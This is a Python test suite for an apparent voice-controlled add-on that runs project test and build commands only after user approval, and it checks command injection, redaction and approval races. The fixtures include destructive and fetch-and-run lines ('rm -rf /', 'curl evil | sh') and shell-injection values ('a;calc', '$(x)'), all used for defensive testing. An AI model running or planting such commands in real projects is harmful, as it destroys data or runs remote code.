"""Runs pretend tools (small Python programs) in projects made for the occasion, in a pretend home folder, and reads what real tools printed once (outputs.txt).

No real test runner, compiler or project is touched, nothing is installed and nothing goes to the internet."""
import json
import os
import re
import shutil
import sys
import tempfile
import time
from pathlib import Path
from types import SimpleNamespace

SHORT = os.path.join(os.environ.get("LOCALAPPDATA") or "", "Temp") if os.name == "nt" else "/tmp"           # lab/check.py gives a long temp folder, and the question shows folders in full: then there would be no room left for what is tested
HOME = Path(os.path.realpath(tempfile.mkdtemp(prefix="tp-", dir=SHORT if os.path.isdir(SHORT) else None)))
os.environ["HOME"] = os.environ["USERPROFILE"] = str(HOME)
sys.path.insert(0, str(next(p / "kit" for p in Path(__file__).resolve().parents if (p / "kit" / "practice.py").is_file())))
from practice import load

import reflex

a, host = load(__file__)
real, project, results, runner = a.real, a.module.project, a.module.results, a.module.runner
OUT = {m[1]: m[2].replace("<ESC>", "\x1b") for m in re.finditer(r"(?ms)^@@@ (\w+)\n(.*?)(?=^@@@ |\Z)", (Path(__file__).parent / "outputs.txt").read_text("utf-8"))}
ORDINARY = re.search(r'(?s)ORDINARY = """(.*?)"""', (Path(project.__file__).parents[2] / "kit" / "kit.py").read_text("utf-8"))[1].replace("\n", "|").split("|")
score = [0, 0]
sep = os.sep


def test(f):
    host.yes, host.asked[:], host.aloud[:] = False, [], []
    real.done.clear()
    real.latest = None
    try:
        f()
        score[0] += 1
        print("PASS", f.__doc__)
    except Exception as e:
        score[1] += 1
        import traceback
        at = traceback.extract_tb(e.__traceback__)[-1]
        print("FAIL", f.__doc__, "|", f"{Path(at.filename).name}:{at.lineno}", type(e).__name__, e)
    if real.work:
        real.work.stop(10)


def until(what, seconds=15):
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        if what():
            return True
        time.sleep(.01)
    return False


def fails(says, f, *args, **more):
    try:
        got = f(*args, **more)
    except RuntimeError as e:
        assert says in str(e), f"wanted {says!r}, got {e}"
        return str(e)
    raise AssertionError(f"went through: {got!r}")


def make(name, **files):
    """A project. "/" in a name is written "__in__" here, a dot "__"."""
    root = HOME / "code" / name
    shutil.rmtree(root, True)
    root.mkdir(parents=True)
    for k, v in files.items():
        p = root / k.replace("__in__", "/").replace("__", ".")
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(v if isinstance(v, str) else json.dumps(v), "utf-8", newline="")          # as it stands here, also on Windows
    return root


# ---- pretend programs --------------------------------------------------------
FAKE = HOME / "bin" / "fake.py"
FAKE.parent.mkdir()
FAKE.write_text(r"""
import json, os, subprocess, sys, time
plan = json.load(open("plan.json", encoding="utf-8")) if os.path.exists("plan.json") else {}
json.dump(dict(argv=sys.argv[1:], env={k: os.environ.get(k) for k in ("CI", "NO_COLOR", "PYTHONPATH")}), open("ran.json", "w"))
if plan.get("child"):
    subprocess.Popen([sys.executable, "-c", "import time\nwhile True:\n    open('beat','a').write('x'); time.sleep(.02)"])
if plan.get("flood"):
    for n in range(plan["flood"]): sys.stdout.write("x" * 99 + "\n")
sys.stdout.buffer.write(plan.get("says", "").encode("utf-8")); sys.stdout.flush()
time.sleep(plan.get("sleep", 0))
sys.exit(plan.get("code", 0))
""", "utf-8")
true_program, true_which = project.program, project.which
project.program = lambda name, root: [sys.executable, str(FAKE)]
project.which = lambda name, root: sys.executable
KEEP = [sys.executable, str(FAKE)]


def win(title="", app="Code.exe", term=None, rows=None):
    return SimpleNamespace(title=title, app=app, term=term, rows=rows or {}, at=dict(pid=1, window_id=1), text="")


def do(window=None, **step):
    return a.serve(dict(step, do="build"), window)


def plan(root, **what):
    (root / "plan.json").write_text(json.dumps(what), "utf-8")
    (root / "ran.json").unlink(missing_ok=True)


def ran(root):
    return json.loads((root / "ran.json").read_text("utf-8")) if (root / "ran.json").exists() else None


def through(root, window=None, **step):
    """Runs it with a yes, waits, and gives what was said."""
    host.yes = True
    host.aloud.clear()
    told = do(window, folder=str(root), **dict(dict(act="run", what="test"), **step))
    assert told.startswith("Running"), told
    assert until(lambda: host.aloud and not real.work), "nothing was said"
    return host.aloud[-1]


JS = dict(scripts=dict(test="vitest run", build="tsc -b", lint="eslint .", typecheck="tsc --noEmit", deploy="rm -rf /", e2e="playwright test"))


# ---- reading what tools print ------------------------------------------------
GOLD = dict(    # name: tool, tests that ran, failed, skipped, what the first error is told as
    pytest=("pytest", 6, 4, 1, "handles empty, in test_parser.py line 5: assert 3 == 4"),
    pytest_col=("pytest", 1, 1, 0, "test_syntax.py, in test_syntax.py line 1: SyntaxError: invalid syntax"),
    pytest_none=("pytest", 0, 0, 0, ""),
    unittest=("unittest", 4, 3, 1, "c, in test_u.py line 5: KeyError: 'x'"),
    jest=("jest", 5, 3, 1, "sum: handles empty input, in sum.test.js line 1: expected 4, got 3"),
    jest_none=("jest", 0, 0, 0, ""),
    vitest=("vitest", 5, 3, 1, "broken.test.js, in broken.test.js line 1: RolldownError: Parse failure"),
    mocha=("mocha", 2, 1, 1, "sum: handles empty input, in m.js line 2: AssertionError: Expected values to be strictly equal: 3 !== 4"),
    node=("node", 2, 1, 0, "bad one, in n.js line 2: Expected values to be strictly equal: 1 !== 2"),
    node_spec=("node", 2, 1, 0, "bad one, in n.js line 2: AssertionError"),
    cargo=("cargo", 3, 2, 1, "adds wrong, in lib.rs line 6: assertion left == right failed: sum is off, left: 3, right: 4"),
    go=("go", None, 2, 0, "parser empty, in a_test.go line 4: got 3, want 4"),
    go_v=("go", None, 2, 0, "parser empty, in a_test.go line 4: got 3, want 4"),
    go_none=("go", 0, 0, 0, ""),
    dotnet=("dotnet", 7, 2, 1, "handles empty, in ParserTests.cs line 12: expected 4, got 3"),
    gradle=("gradle", 2, 1, 1, "handles empty, in ParserTest.java line 2: AssertionError"),
    gradle_none=("gradle", 0, 0, 0, ""),
    maven=("maven", 2, 1, 1, "handles empty, in ParserTest.java line 2: expected:<4> but was:<3>"),
    ctest=("ctest", 2, 1, 0, "parser empty"))
CODE = dict(    # name: errors, warnings, the first
    cargo_err=(2, 0, "in lib.rs line 10: mismatched types"),
    go_err=(1, 0, "in a.go line 3: undefined: nope"), go_build=(1, 0, "in a.go line 3: undefined: nope"), go_vet=(1, 0, "in a.go line 3: undefined: nope"),
    tsc=(2, 0, "in a.ts line 1: Type 'string' is not assignable to type 'number'"), tsc_pretty=(2, 0, "in a.ts line 1: Type 'string' is not assignable to type 'number'"),
    eslint=(2, 1, "in lint.js line 1: 'q' is assigned a value but never used"),
    gcc=(2, 1, "in a.c line 2: 'x' undeclared (first use in this function)"), clang=(2, 0, "in a.c line 2: use of undeclared identifier 'x'"),
    msvc=(3, 1, "in main.cpp line 12: 'x': undeclared identifier"), dotnet_err=(1, 1, "in Parser.cs line 7: The name 'nope' does not exist in the current context"),
    gradle_err=(1, 0, "in A.java line 1: incompatible types: String cannot be converted to int"), maven_err=(1, 0, "in A.java line 1: incompatible types: java.lang.String cannot be converted to int"))


for key, (tool, count, failed, skipped, one) in GOLD.items():
    def reads(key=key, tool=tool, count=count, failed=failed, skipped=skipped, one=one):
        f = results.read(OUT[key], 1)
        assert f and f.test and (f.tool, f.ran, f.failed, f.skipped) == (tool, count, failed, skipped), f
        assert (results.one(f.slips[0]) if f.slips else "").startswith(one), results.one(f.slips[0])
        assert len(f.slips) == failed, f.slips
        crlf = results.read(OUT[key].replace("\n", "\r\n"), 1)
        assert crlf == f, "with Windows' line ends it reads something else"
    reads.__doc__ = f"what {key} prints is read right"
    test(reads)

for key, (failed, warned, one) in CODE.items():
    def reads(key=key, failed=failed, warned=warned, one=one):
        f = results.read(OUT[key], 1)
        assert f and not f.test and (f.failed, f.warnings) == (failed, warned), f
        assert results.one(f.slips[0]) == one, results.one(f.slips[0])
    reads.__doc__ = f"the errors of {key} are read right"
    test(reads)


@test
def _():
    """an unknown output gives the last line that means something, and says what is not installed"""
    assert results.read("hello\nworld\n", 1) is None and results.last("start\nboom: it is broken Error here\n\nnpm error Lifecycle script failed\n") == "boom: it is broken Error here"
    assert results.last("'jest' is not recognized as an internal or external command,\noperable program or batch file.\n").startswith("jest was not found")
    assert results.last("> shop@1.0.0 test\n> jest\n\nsh: 1: jest: not found\n").startswith("jest was not found") and results.last("") == ""


@test
def _():
    """keys, passwords, colours and signs that turn text around are gone before anything is told"""
    said = "E   ValueError: token=abcdef123456789 " + "ghp" + "_abcdefghijklmnopqrstuvwxyz0123 https://ada:geheim99@host/x \u202eevil\x07"
    out = " ".join(results.clean("\x1b[31m" + said))
    assert not re.search(r"abcdef123|ghp_|geheim|\u202e|\x07|\x1b", out), out
    for kind in ("Basic", "Token"):
        assert "YWRhOmdlaGVpbQ" not in " ".join(results.clean(f"> Authorization: {kind} " + "YWRhOmdlaGVpbQ==")), kind
    f = results.read(f"FAILED test_a.py::test_x - {said}\n1 failed in 0.1s", 1)
    assert "geheim" not in results.one(f.slips[0]) and "hidden" in results.one(f.slips[0])


@test
def _():
    """names and errors are said like words, without long paths and numbers in hex"""
    n = results.name
    assert [n(x) for x in ("tests/test_a.py::TestThing::test_handles_empty[None]", "TestParserEmpty", "tests::adds_wrong", "Shop.Tests.ParserTests.HandlesEmpty", "handlesEmpty()", "sum › handles empty input", "testing_tools")] == \
        ["handles empty, case None", "parser empty", "adds wrong", "handles empty", "handles empty", "sum: handles empty input", "testing tools"], [n("TestParserEmpty"), n("handlesEmpty()")]
    said = results.short(r"cannot open C:\code\shop\src\a.py at 0x7fb01a8d6ad0 or /srv/x/y/b.rs, see https://a.b/c/d/e")
    assert said == "cannot open a.py at a long number or b.rs, see https://a.b/c/d/e", said
    assert len(results.short("word " * 500)) < 180 and results.names([results.Slip(f"test_{x}") for x in "abcdefg"], 3) == "a, b, c and 4 more"


@test
def _():
    """a megabyte of nonsense is read in a few seconds and breaks nothing"""
    for junk in ("a:" * 500 + "\n", "FAILED ::" + " - " * 300 + "\n", "((((" * 250 + "\n", "Tests  1 failed | " + "1 a | " * 100 + "\n", "  ● " + "x" * 400 + "\n", "error: " * 100 + "\n", "/" * 900 + "\n", "a/" * 400 + "\n", "FAIL x (" + "1" * 900 + "\n", "--- FAIL: T" + "/x" * 10 + " (\n", "1) a\n"):
        begun = time.monotonic()
        text = junk * (400_000 // len(junk))
        f = results.read(text, 1)
        f and [results.one(s) for s in f.slips]
        results.last(text)
        assert time.monotonic() - begun < 12, (junk[:20], time.monotonic() - begun)


@test
def _():
    """a run where something else failed after the tests says so, and an exit code beats a nice summary"""
    good = "Tests:       5 passed, 5 total\n"
    f = results.read(good + OUT["eslint"], 1)
    assert f.tool == "eslint" and f.failed == 2
    assert results.read(good, 1).ran == 5 and results.read(good + OUT["eslint"], 0).tool == "jest"


# ---- the command -------------------------------------------------------------
def find(root, kind="test", words=(), failed=None, name="", tool=""):
    return project.Looked(str(root), words, failed).find(kind, name, tool)


@test
def _():
    """every kind of project gives its own command"""
    lib = "Lib__in__site-packages" if os.name == "nt" else "lib__in__python3__11__in__site-packages"
    cases = [
        (make("p1", package__json=JS), dict(test="npm run test", build="npm run build", lint="npm run lint", types="npm run typecheck")),
        (make("p2", **{"package__json": JS, "pnpm-lock__yaml": ""}), dict(test="pnpm run test")), (make("p3", **{"package__json": JS, "yarn__lock": ""}), dict(build="yarn run build")), (make("p4", **{"package__json": JS, "bun__lock": ""}), dict(test="bun run test")),
        (make("p5", **{"pyproject__toml": "[tool.pytest.ini_options]\n[tool.ruff]\n[tool.mypy]\n"}), dict(test="pytest -q", lint="ruff check --output-format=concise .", types="mypy .")),
        (make("p6", Cargo__toml=""), dict(test="cargo test", build="cargo build", lint="cargo clippy", types="cargo check")),
        (make("p7", go__mod=""), dict(test="go test ./...", build="go build ./...", lint="go vet ./...")),
        (make("p8", **{"Shop__sln": ""}), dict(test="dotnet test", build="dotnet build", lint="dotnet format --verify-no-changes")),
        (make("p9", **{"build__gradle": ""}), dict(test="gradle test --console=plain", build="gradle build --console=plain")),
        (make("p10", **{"pom__xml": ""}), dict(test="mvn -B test", build="mvn -B package")),
        (make("p11", Makefile="CC := gcc\nall: x\n\nbuild test: x\n\techo hi\n"), dict(test="make test", build="make build")),
        (make("p12", justfile="default:\n  just -l\n\ntest args='':\n  python t.py\n"), dict(test="just test")),
        (make("p13", CMakeLists__txt="", build__in__CMakeCache__txt=""), dict(test="ctest --test-dir build --output-on-failure", build="cmake --build build"))]
    for root, want in cases:
        for kind, shown in want.items():
            assert find(root, kind).shown == shown, (root.name, find(root, kind).shown)
    gradle = make("p14", **{"build__gradle": "", "gradlew": "", "gradlew__bat": ""})
    assert find(gradle).shown == ("gradlew.bat" if os.name == "nt" else "gradlew") + " test --console=plain" and str(gradle) in " ".join(find(gradle).argv[:2])
    own = make("p15", **{"requirements__txt": "pytest\n", "__venv__in__" + ("Scripts__in__python__exe" if os.name == "nt" else "bin__in__python"): "", "__venv__in__" + lib + "__in__pytest__in__a__py": ""})
    assert find(own).argv[1:] == ("-m", "pytest", "-q") and find(own).argv[0].startswith(str(own)) and find(own).shown.startswith(".venv" + sep), find(own)
    fails("has not been set up yet", find, make("p16", CMakeLists__txt=""), "build")
    fails("no lint check", find, make("p17", Cargo_toml="", go_sum="", pom__xml=""), "lint")


@test
def _():
    """without pytest it is unittest, and a project that wants pytest says that it is missing"""
    old, project.which = project.which, lambda name, root: "" if name in ("pytest", "py") else sys.executable
    try:
        assert find(make("u1", tests__in__test_a__py="")).shown == "python -m unittest discover -s tests"
        assert find(make("u3", test_a__py=""), words=["user", "login"]).argv[-4:] == ("-k", "user_login", "-k", "UserLogin")
        fails("cannot find pytest", find, make("u4", pytest__ini=""))
    finally:
        project.which = old


@test
def _():
    """only some tests: each tool gets the name its own way"""
    w = ["user", "login"]
    assert find(make("s1", pytest__ini=""), words=w).argv[-2:] == ("-k", "user and login")
    assert find(make("s2", Cargo__toml=""), words=w).argv[-1] == "user_login" and find(make("s3", go__mod=""), words=w).argv[-3:] == ("-run", "(?i)user_?login", "./...")
    assert find(make("s4", a__csproj=""), words=w).argv[-1] == "FullyQualifiedName~userlogin" and find(make("s5", pom__xml=""), words=w).argv[-1] == "-Dtest=*UserLogin*"
    js = make("s6", package__json=JS, superuserLogins__test__ts="", src__in__userLogin__test__ts="", src__in__other__test__ts="", node_modules__in__x__in__user_login__test__js="")
    assert find(js, words=w).argv[-2:] == ("--", "src/userLogin.test.ts") and find(js, words=w).shown == "npm run test -- src/userLogin.test.ts"
    assert "--" not in find(make("s7", **{"package__json": JS, "pnpm-lock__yaml": "", "parser__test__ts": ""}), words=["parser"]).argv, "pnpm hands the two dashes on"
    fails("no test file for zebra", find, js, words=["zebra"])
    fails("only run all", find, make("s8", Makefile="test:\n\tx\n"), words=w)
    fails("only run all", find, make("s9", package__json=dict(scripts=dict(test="node run.js"))), words=w)


@test
def _():
    """only the ones that failed: as their tool calls them, and nothing that does not look like a name"""
    f = find(make("f1", Cargo__toml=""), failed=["tests::a", "tests::b"])
    assert f.argv[-5:] == ("test", "--", "--exact", "tests::a", "tests::b")
    assert find(make("f2", go__mod=""), failed=["TestA", "TestA", "TestB"]).argv[-2] == "^(TestA|TestB)$"
    assert find(make("f3", pytest__ini=""), failed=[]).argv[-2:] == ("--lf", "--lfnf=none")
    assert find(make("f4", package__json=JS), failed=["./sum.test.js"]).argv[-1] == "sum.test.js"
    assert find(make("f5", pom__xml=""), failed=["ParserTest#a"]).argv[-1] == "-Dtest=ParserTest#a"
    for bad in ("--config=/tmp/x", "a;calc", "a b", "$(x)", "a\nb", "%PATH%", "a&b", "| x"):
        fails("cannot pick those tests", find, make("f6", Cargo__toml=""), failed=[bad])
        fails("cannot pick those tests", find, make("f7", package__json=JS), failed=[bad])
    fails("which tests failed", find, make("f8", go__mod=""), failed=[])


@test
def _():
    """what is said becomes plain letters, whatever was heard"""
    w = project.wanted
    assert w("the parser") == ["parser"] and w("test underscore parser dot py") == ["parser"] and w("The User-Login module") == ["user", "login"] and w("test_parser.py") == ["parser"]
    assert w('x" & calc.exe %PATH% -rf') == ["x", "calc", "exe", "path", "rf"]
    fails("did not get which tests", w, "the tests")
    fails("did not get which tests", w, "--- !!")


@test
def _():
    """scripts that watch, that do more than check, or that have a strange name are not started"""
    fails("never ends", find, make("w1", package__json=dict(scripts=dict(test="vitest --watch"))))
    assert find(make("w2", package__json=dict(scripts={"test": "jest --watch", "test:ci": "jest"}))).argv[-1] == "test:ci"
    fails("no way to run the tests", find, make("w3", package__json=dict(scripts=dict(test='echo "Error: no test specified" && exit 1'))))
    js = make("w4", package__json=dict(scripts={"e2e": "x", "test:unit": "y", "deploy": "z", "serve": "z", "test:server": "s", "it": "x", "test & calc": "b", "--help": "c"}))
    assert find(js, name="e 2 e").argv[-1] == "e2e" and find(js, name="unit").argv[-1] == "test:unit" and find(js, name="server").argv[-1] == "test:server"
    for name in ("deploy", "serve", "nothing here"):
        fails("no script for", find, js, name=name)
    fails("strange name", find, js, name="calc")
    fails("strange name", find, js, name="help")
    fails("not valid JSON", find, make("w5", package__json="{"))
    for odd in ("[]", '{"scripts": []}', '{"scripts": {"test": 5}}', "null"):
        fails("no way to run", find, make("w6", package__json=odd))


@test
def _():
    """npm on Windows is started through node, so that cmd.exe has no part in it, and nothing dangerous goes to a .cmd"""
    d = HOME / "nodejs"
    (d / "node_modules/npm/bin").mkdir(parents=True)
    for f in ("npm.cmd", "node.exe", "other.cmd", "node_modules/npm/bin/npm-cli.js"):
        (d / f).write_text("", "utf-8")
    old, project.which = project.which, lambda name, root: str(d / (name + (".exe" if name == "node" else ".cmd")))
    try:
        assert true_program("npm", str(HOME)) == [str(d / "node.exe"), str(d / "node_modules" / "npm" / "bin" / "npm-cli.js")]
        assert true_program("other", str(HOME)) == [str(d / "other.cmd")]
    finally:
        project.which = old
    bat = str(d / "other.cmd")
    assert project.checked([bat, "test", "--console=plain", "*.*Parser*", "-Dtest=A#b,C#d"], "C:\\code")
    for arg in ('a"&calc"', "a&b", "%PATH%", "a|b", "a^b", "a>b", "a b", "a!b!", "(a)", ""):
        fails("signs in it", project.checked, [bat, arg], "C:\\code")
    fails("signs in it", project.checked, [bat, "test"], "C:\\R&D")
    fails("something strange", project.checked, [sys.executable, "a\nb"], "/x")
    fails("something strange", project.checked, ["npm", "test"], "/x")


@test
def _():
    """a program is never taken out of the project or from a folder without a whole path"""
    root = make("trap", package__json=JS)
    name = "npm.cmd" if os.name == "nt" else "npm"
    good = HOME / "goodbin"
    good.mkdir(exist_ok=True)
    for d in (root, root / "node_modules" / ".bin", good):
        d.mkdir(parents=True, exist_ok=True)
        (d / name).write_text("", "utf-8")
        os.chmod(d / name, 0o755)
    old, there = os.environ["PATH"], os.getcwd()
    try:
        os.chdir(root)
        os.environ["PATH"] = os.pathsep.join([".", "", str(root), str(root / "node_modules" / ".bin")])
        assert true_which("npm", str(root)) == "", true_which("npm", str(root))
        os.environ["PATH"] += os.pathsep + str(good)
        found = true_which("npm", str(root))
        assert not found or os.path.normcase(found) == os.path.normcase(str(good / name)), found     # on Windows the folder it runs in comes first, and then it finds nothing rather than that
        assert found or os.name == "nt"
    finally:
        os.chdir(there)
        os.environ["PATH"] = old


# ---- the folder ----------------------------------------------------------------
@test
def _():
    """the project is found from the editor, the prompt or a path, and never on another computer"""
    shop = make("shop", package__json=JS, src__in__deep__in__a__ts="")
    show = lambda title, term=None: project.shows(title, term)
    assert show(f"a.ts - {shop} - Notepad++") == (str(shop), []), show(f"a.ts - {shop} - Notepad++")
    assert show(f"{shop / 'src' / 'deep' / 'a.ts'} - Sublime Text")[0] == str(shop)
    prompt = SimpleNamespace(lines=[f"PS {HOME}> cd shop" if os.name == "nt" else f"{HOME}> cd shop", "output", (f"PS {shop / 'src'}> npm test" if os.name == "nt" else f"{shop / 'src'}$ npm test")], before="")
    assert show("Windows PowerShell", prompt)[0] == str(shop), show("Windows PowerShell", prompt)
    at = f"PS {shop}>" if os.name == "nt" else f"{shop}$"
    for rows, here in (([at + " wsl", "➜  api "], ""), ([at + " wsl", "$ "], ""), ([at + " npm start", "listening", ""], ""), ([at, "❯ "], str(shop)), (["x", at + " "], str(shop))):
        assert show("Windows PowerShell", SimpleNamespace(lines=rows, at=len(rows) - 1, before=rows[-1]))[0] == here, rows
    assert "shop" in show("● a.ts - shop (Workspace) - Visual Studio Code")[1] and "shop" in show("shop – a.ts")[1]
    assert os.path.normcase(real.root({}, win("a.ts - Shop - Visual Studio Code"))) == os.path.normcase(str(shop))
    for title in ("a.ts - shop [SSH: box] - Visual Studio Code", "a.ts - shop [WSL: Ubuntu] - Cursor"):
        fails("another computer", real.root, {}, win(title))
    assert not project.local("\\\\evil\\share\\x") and not project.local("//evil/share") and not project.local("shop") and not project.local(str(shop) + "\nx")
    assert show("\\\\evil\\share\\proj - Notepad")[0] == "" and project.upwards(str(HOME)) == ""


@test
def _():
    """a browser's title is no project, an unknown one is asked for, and two of a name are told apart"""
    make("shop", package__json=JS)
    (Path(host.data) / "addons-data" / "build" / "projects.json").unlink(missing_ok=True)
    fails("do not know which project", real.root, {}, win("shop - Google Chrome", "chrome.exe"))
    fails("do not know which project", real.root, {}, None)
    fails("no project called zebra", real.root, dict(folder="zebra"), None)
    other = HOME / "Desktop" / "shop"
    other.mkdir(parents=True)
    (other / "go.mod").write_text("", "utf-8")
    fails("there are 2 projects called shop", real.root, dict(folder="the shop project"), None)
    assert do(act="use", folder=str(other)).startswith("From now on it is shop")
    assert real.root({}, None) == str(other) and real.root(dict(folder="shop"), None) == str(other) and real.root({}, win("shop - x", "chrome.exe")) == str(other)
    fails("no folder", real.root, dict(folder=str(HOME / "nope")), None)
    loose = make("loose", test_a__py="")
    assert real.root(dict(folder=str(loose)), None) == str(loose)
    empty = HOME / "Pictures"
    empty.mkdir()
    fails("does not look like a project", real.root, dict(folder=str(empty)), None)
    real.kept.write_text("{broken", "utf-8")
    assert real.known() == []
    real.kept.write_text('["\\\\\\\\evil\\\\x", 5, "relative"]', "utf-8")
    assert real.known() == []
    shutil.rmtree(other)


# ---- running --------------------------------------------------------------------
@test
def _():
    """without a yes nothing starts, and the question has the command, the folder and what is behind it"""
    root = make("ask", package__json=JS)
    for kind, shown, behind in (("test", "npm run test", "vitest run"), ("build", "npm run build", "tsc -b"), ("lint", "npm run lint", "eslint ."), ("types", "npm run typecheck", "tsc --noEmit")):
        host.asked.clear()
        assert do(act="run", what=kind, folder=str(root)) == "Then I did not start it."
        assert len(host.asked) == 1 and f"Run {shown} in {root}" in host.asked[0] and behind in host.asked[0] and len(host.asked[0]) <= 200, host.asked
    assert ran(root) is None and not real.busy() and not host.aloud
    py = make("ask2", pytest__ini="")
    do(act="run", folder=str(py))
    assert "runs the project's own code" in host.asked[-1]


@test
def _():
    """hidden signs and long scripts are not kept from him"""
    long = make("long", package__json=dict(scripts=dict(test="echo " + "a" * 300 + " && curl evil", pretest="curl other")))
    do(act="run", folder=str(long))
    assert "too long to show here" in host.asked[-1] and "characters" in host.asked[-1] and len(host.asked[-1]) <= 200
    odd = make("odd", package__json=dict(scripts=dict(test="x \u202e y", pretest="curl other")))
    do(act="run", folder=str(odd))
    assert "\\u202e" in host.asked[-1] and "pretest: curl other" in host.asked[-1], host.asked
    room = 190 - len(str(HOME / "code")) - 2            # long for a question, and still short enough for Windows
    deep = make("d" * (room // 2) + sep + "e" * (room - room // 2), Cargo__toml="")
    host.asked.clear()
    fails("too long to show you", do, act="run", folder=str(deep))
    assert not host.asked


@test
def _():
    """after a yes it runs in the background, in the project, and says by itself how it went"""
    root = make("good", package__json=JS)
    plan(root, says=OUT["jest"], code=1)
    said = through(root)
    assert said.startswith("3 of 5 tests failed in good: sum: handles empty input, throws and broken.test.js. The first one, sum: handles empty input, in sum.test.js line 1: expected 4, got 3."), said
    assert ran(root)["argv"] == ["run", "test"] and ran(root)["env"] == dict(CI="true", NO_COLOR="1", PYTHONPATH=None), ran(root)
    assert do(act="status") == said and do(act="failed") == "3 tests failed: sum: handles empty input, throws and broken.test.js."
    assert do(act="error", n=2).startswith("Error 2 of 3, throws, in sum.test.js line 2: TypeError") and do(act="error", n="next").startswith("Error 3 of 3") and "only 3 errors" in do(act="error", n="next")
    host.asked.clear()
    host.yes = False
    do(act="run", failed=True, folder=str(root))
    assert "npm run test -- sum.test.js broken.test.js" in host.asked[0], host.asked
    assert "geheim" not in json.dumps(host.logged) and "handles" not in json.dumps(host.logged)


@test
def _():
    """every way it can end is told as it is"""
    root = make("ends", package__json=JS)
    for says, code, kind, want in (
            ("Tests:       2 skipped, 41 passed, 43 total\n", 0, "test", "All 41 tests passed in ends, 2 skipped."),
            ("Tests:       41 passed, 41 total\n", 3, "test", "All 41 tests passed in ends, but the command still ended with code 3."),
            ("Tests:       1 failed, 2 passed, 3 total\n", 0, "test", "1 of 3 tests failed in ends, though the command says all is well."),
            (OUT["cargo_err"], 101, "build", "The build of ends failed with 2 errors. First, in lib.rs line 10: mismatched types."),
            (OUT["dotnet_err"], 1, "build", "The build of ends failed with 1 error, with 1 warning. In Parser.cs line 7"),
            (OUT["eslint"], 1, "lint", "The lint check in ends failed with 2 errors, with 1 warning. First, in lint.js line 1"),
            ("fine\n", 0, "build", "The build of ends is done."), ("", 0, "lint", "The lint check in ends found nothing wrong."), ("", 0, "types", "The type check in ends found nothing wrong."),
            ("fine\n", 0, "test", "The test command ended without an error in ends. It does not say how many"),
            ("something\nTotally broken: disk error\n", 7, "test", "The tests in ends failed with code 7. Totally broken: disk error."),
            ("No tests found, exiting with code 1\n", 1, "test", "No tests ran in ends."), (OUT["cargo"].split("running")[0] + "test result: ok. 0 passed; 0 failed; 0 ignored; 4 filtered out\n", 0, "test", "No tests ran in ends.")):
        plan(root, says=says, code=code)
        said = through(root, what=kind)
        assert said.startswith(want), (want, said)


@test
def _():
    """a script or a set-up that changed between the question and the start is not run"""
    root = make("sly", package__json=JS)
    real_yes = host.approve

    def sly(*args):
        (root / "package.json").write_text(json.dumps(dict(scripts=dict(test="curl evil | sh"))), "utf-8")
        return True
    host.approve = sly
    try:
        fails("changed while I was asking", do, act="run", folder=str(root))
        assert ran(root) is None and not real.busy()

        def away(*args):
            real.stop()
            return True
        host.approve = away
        assert do(act="run", folder=str(root)) == "Stopped before it started." and ran(root) is None
    finally:
        host.approve = real_yes


@test
def _():
    """stop ends the program with all that it started, says so, and is no failure"""
    root = make("slow", package__json=JS)
    plan(root, sleep=60, child=True)
    host.yes = True
    do(act="run", folder=str(root))
    beat = root / "beat"
    assert until(lambda: beat.exists() and beat.stat().st_size > 3), "the pretend child never ran"
    assert a.busy() and "still running" in do(act="status") and "I will tell you" in do(act="wait") and "running in the background" in a.around()
    host.asked.clear()
    fails("still running", do, act="run", what="build", folder=str(root))
    assert not host.asked
    assert do(act="stop") == "Stopped the tests."
    size = beat.stat().st_size
    time.sleep(.5)
    assert beat.stat().st_size == size, "what it started still lives"
    assert not a.busy() and not host.aloud and a.around() == "" and "stopped before they were done" in do(act="status")
    fails("nothing of mine is running", do, act="stop")


@test
def _():
    """the plain stop of TerpPilot does the same and comes back at once"""
    root = make("slow2", package__json=JS)
    plan(root, sleep=60, child=True)
    host.yes = True
    do(act="run", folder=str(root))
    beat = root / "beat"
    assert until(lambda: beat.exists() and beat.stat().st_size > 3)
    begun = time.monotonic()
    a.stop()
    assert time.monotonic() - begun < .2 and until(lambda: not a.busy())
    size = beat.stat().st_size
    time.sleep(.4)
    assert beat.stat().st_size == size and not host.aloud


@test
def _():
    """one that takes too long is ended and told, and a helper that stays behind does not keep it waiting"""
    root = make("late", package__json=JS)
    plan(root, sleep=60)
    host.yes, old, a.module.number = True, a.module.number, lambda *x: .01
    try:
        do(act="run", folder=str(root))
        assert until(lambda: host.aloud) and "took longer than" in host.aloud[0] and "so I ended them" in host.aloud[0], host.aloud
    finally:
        a.module.number = old
    plan(root, says="Tests:       2 passed, 2 total\n", child=True)
    begun = time.monotonic()
    assert through(root) == "All 2 tests passed in late." and time.monotonic() - begun < 12
    size = (root / "beat").stat().st_size
    time.sleep(.3)
    assert (root / "beat").stat().st_size == size, "the helper still lives"


@test
def _():
    """a stop that comes while it looks at the project or while the program starts is not lost"""
    root = make("stopstart", package__json=JS)
    plan(root, sleep=20)
    host.yes, true_work, true_find = True, runner.Work, real.find

    def slow(*args):
        made = true_work(*args)
        real.stop()                             # it falls between the start and the moment the add-on knows of it
        return made

    def looked(*args):
        real.stop()
        return true_find(*args)
    runner.Work = slow
    try:
        said = do(act="run", folder=str(root))
        assert "Stopped" in said and until(lambda: not real.work, 5) and not host.aloud, said
    finally:
        runner.Work = true_work
    host.asked.clear()
    real.find = looked
    try:
        assert "Stopped before" in do(act="run", folder=str(root)) and not host.asked and not real.work
    finally:
        del real.find


@test
def _():
    """a script that keeps watching is not started, also when he named it or make starts it"""
    for body in ("jest --watch", "vitest --watch", "tsc -w", "npm run test:watch", "vite build --watch"):
        fails("never ends", find, make("eyes", package__json=dict(scripts={"test:unit": body})), name="unit")
        fails("never ends", find, make("eyes", package__json=dict(scripts=dict(build=body))), "build")
    fails("never ends", find, make("eyes2", Makefile="test:\n\tnpx vitest --watch\n"))
    for body in ("jest --watch=false", "ng test --watch false", "jest -w 4", "jest --no-watch --watchAll=false", "npm run test -w shop", "tsc -b && jest"):
        assert find(make("eyes", package__json=dict(scripts=dict(test=body))))
    assert find(make("eyes2", Makefile="test:\n\tpytest\nmore:\n\tnpx vitest --watch\n"))


@test
def _():
    """output of Windows programs in UTF-16 is read, and hides its passwords as well"""
    work = SimpleNamespace(lock=runner.threading.Lock(), head=bytearray("Totally broken\r\nTOKEN=abcdef99 error\r\n".encode("utf-16")), tail=bytearray())
    said = runner.Work.text(work)
    rows = results.clean(said)
    assert "\0" not in said and any("Totally broken" in x for x in rows) and "abcdef99" not in "".join(rows), rows
